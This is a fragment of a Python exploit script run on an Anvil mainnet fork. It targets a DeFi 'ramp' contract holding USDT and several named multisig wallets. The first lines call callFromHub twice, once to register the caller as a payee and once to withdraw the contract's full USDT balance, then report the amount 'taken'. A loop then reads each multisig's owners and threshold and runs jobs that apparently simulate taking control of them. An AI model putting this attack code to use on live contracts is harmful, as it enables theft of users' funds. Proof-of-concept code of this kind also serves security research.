    env='0x'+f.sc(RAMP,'envoy()')[-40:]; rel(env); sp='0x'+f.sc(RAMP,'spoke()')[-40:]; rg='0x'+f.sc(sp,'spokeRegistry()')[-40:]; T_='0xdac17f958d2ee523a2206206994597c13d831ec7'; ai=int(f.sc(rg,'assetToId(address,uint256)',(T_,0)),16); pid=int(f.sc(RAMP,'poolId()'),16); q=bal(T_,RAMP); b0=bal(T_,ME); p32=hb_(ME)+bytes(12)
    step('   he allows himself as a payee',f.tx(ME,env,E('callFromHub(uint64,address,bytes)',pid,RAMP,encode(['uint8','uint128','bytes32','bool'],[2,ai,p32,True])))); step('   and withdraws',f.tx(ME,env,E('callFromHub(uint64,address,bytes)',pid,RAMP,encode(['uint8','uint128','uint128','bytes32'],[3,ai,q,p32])))); print('      USDT taken',(bal(T_,ME)-b0)/1e6,'left',bal(T_,RAMP)/1e6)
FULL={'71a4d411':'0x71a4d411b5f7941dee020417fca30413712f1646','cd35671d':'0xcd35671dcab88d05ee29dc4d360181529390b17f','97117300':'0x9711730060c73ee7fcfe1890e8a0993858a7d225'}
JOBS=[('71a4d411',ondotl),('cd35671d',ondoadm),('97117300',cfg)]
FM=lambda p:FULL[p]
try:
    r=Run(f); f.rpc('anvil_setBalance',[ME,hex(10**19)]); O=lambda n,c_:json.load(open(f'fx/out/{n}.sol/{c_}.json'))['deployedBytecode']['object']; f.rpc('anvil_setCode',[DI,O('D','D')]); f.rpc('anvil_setCode',[AY,O('Y','A')])
    for p,j in JOBS:
        if sys.argv[1:] and p not in sys.argv[1:]: continue
        S=FM(p)
        if S not in I:
            o_=f.sc(S,'getOwners()')[2:]; ow_=['0x'+o_[128+64*i+24:192+64*i] for i in range(int(o_[64:128],16))]; t_=f.sc(S,'getThreshold()'); t_=t_ if isinstance(t_,str) and len(t_)>2 else f.sc(S,'required()'); I[S]=(int(t_,16),ow_); cs_={x:f.rpc('eth_getCode',[x,'latest']) for x in ow_}; KD.update({x:'eoa' for x in ow_ if len(cs_[x])<4 or cs_[x].startswith('0xef0100')}); print('  owners with code',[x for x in ow_ if x not in KD])
        sn=f.rpc('evm_snapshot',[]); 
        try: nk=len(keys(S))
        except Exception as e: print('##',p,'OWNERS',repr(e)[:150],[(o,KD.get(o)) for o in I[S][1]]); continue
        print('##',p,nk,'keys, guard',slot(S,'0x4a204f620c8c5ccdca3fd54d003badd85ba500436a431f0cbda4f558c93c34c8')[-8:],flush=True)
        try: j(S)
        except Exception as e: print('  FAILED',repr(e)[:300],traceback.format_exc()[-300:].replace(chr(10),' | '))
        f.rpc('evm_revert',[sn])
finally: print('END'); f.close()
